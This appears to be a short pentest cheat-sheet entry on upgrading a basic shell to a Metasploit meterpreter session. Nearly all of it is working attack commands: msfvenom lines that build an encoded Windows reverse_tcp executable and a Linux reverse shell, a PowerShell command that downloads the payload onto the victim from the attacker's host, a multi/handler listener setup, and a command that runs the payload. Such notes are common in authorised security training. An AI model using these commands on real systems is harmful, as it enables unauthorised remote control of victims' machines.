---
name: "Upgrading shell to meterpreter"
url: ""
tagline: "Reverse shell improvement"
order: 7
added: 2022-10-02
---

Shells (https://infinitelogins.com/tag/payloads/)

After getting basic shell access to an endpoint a meterpreter is nicer to continue with.

**[attacker]** Generate a meterpreter shell:

```shell
msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST=[IP] LPORT=[PORT] -f exe -o [SHELL NAME].exe
msfvenom -p linux/x86/shell/reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf > shell-x86.elf
```

![image](https://user-images.githubusercontent.com/100603074/193451669-ff745cf6-e103-4f7e-a266-f7f224dfbb0a.png)

**[victim]** Download to victim endpoint: 

```shell
powershell "(New-Object System.Net.WebClient).Downloadfile('http://<ip>:8000/shell-name.exe','shell-name.exe')"`
```

**[attacker]** Configure listener: 

```shell
use exploit/multi/handler 
set PAYLOAD windows/meterpreter/reverse_tcp 
set LHOST your-ip 
set LPORT listening-port run`
```

**[victim]** Execute payload:

```shell
Start-Process "shell-name.exe"`
```

![image](https://user-images.githubusercontent.com/100603074/193452305-91b769a7-96c4-43d3-b3e2-6e31b3afec27.png)
